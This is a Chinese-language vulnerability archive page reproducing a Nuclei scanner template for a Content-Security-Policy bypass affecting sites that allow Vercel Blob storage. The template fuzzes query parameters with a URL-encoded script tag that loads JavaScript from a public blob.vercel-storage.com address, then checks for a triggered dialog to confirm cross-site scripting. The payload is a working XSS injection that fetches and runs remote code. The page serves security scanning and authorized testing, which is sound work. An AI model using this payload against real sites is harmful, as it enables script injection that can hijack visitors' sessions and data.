---
title: 'vercel-storage-csp-bypass: Content-Security-Policy Bypass - Vercel Storage'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Vercel Storage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vercel-storage-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Ftna-UmOOPJVc-c7mBRy8lhqHjImqlRZ-mEZvvJAlrog4P5J-rAdjYL31Rvzut8bYA53XHBNyzA4QIhGY7j_iCG7hlqEGGEOJ_1BLKVVOnPI9n41HcwFDA
references:
- https://vercel.com/docs/cdn-security/security-headers
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://community.vercel.com/t/persistent-content-security-policy-csp-caching-on/21880
- https://vercel.com/docs/deployment-protection/methods-to-bypass-deployment-protection
- https://github.com/outline/outline/security/advisories/GHSA-gcj7-c9jv-fhgf
- https://www.reddit.com/r/statichosting/comments/1qrfkt8/how_to_properly_set_up_content_security_policies/
---

# vercel-storage-csp-bypass: Content-Security-Policy Bypass - Vercel Storage

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ftna-UmOOPJVc-c7mBRy8lhqHjImqlRZ-mEZvvJAlrog4P5J-rAdjYL31Rvzut8bYA53XHBNyzA4QIhGY7j_iCG7hlqEGGEOJ_1BLKVVOnPI9n41HcwFDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Vercel Storage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: vercel-storage-csp-bypass

info:
  name: Content-Security-Policy Bypass - Vercel Storage
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,vercel-storage,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "vercel.app"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: vercel_storage_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://udgnoz7mccyaowzp.public.blob.vercel-storage.com/a-LAZhjxXucrzBiROqCt4bsY3n6srlWP.js"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "vercel_storage_csp_xss == true"
# digest: 4a0a004730450221009426afc6a310b433cc31954890efc3a510b0d6a6e2935c961a6cfdcce430b91502205b16fc0bb57de2eab9f080594b452f0aba317fbf5614a61610b74375c84415c6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vercel-storage-csp-bypass-content-security-policy-bypass-vercel-storage.yaml`](../../pocs/2025/2025_vercel-storage-csp-bypass-content-security-policy-bypass-vercel-storage.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vercel-storage-csp-bypass.yaml
- https://vercel.com/docs/cdn-security/security-headers
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://community.vercel.com/t/persistent-content-security-policy-csp-caching-on/21880
- https://vercel.com/docs/deployment-protection/methods-to-bypass-deployment-protection
- https://github.com/outline/outline/security/advisories/GHSA-gcj7-c9jv-fhgf
- https://www.reddit.com/r/statichosting/comments/1qrfkt8/how_to_properly_set_up_content_security_policies/
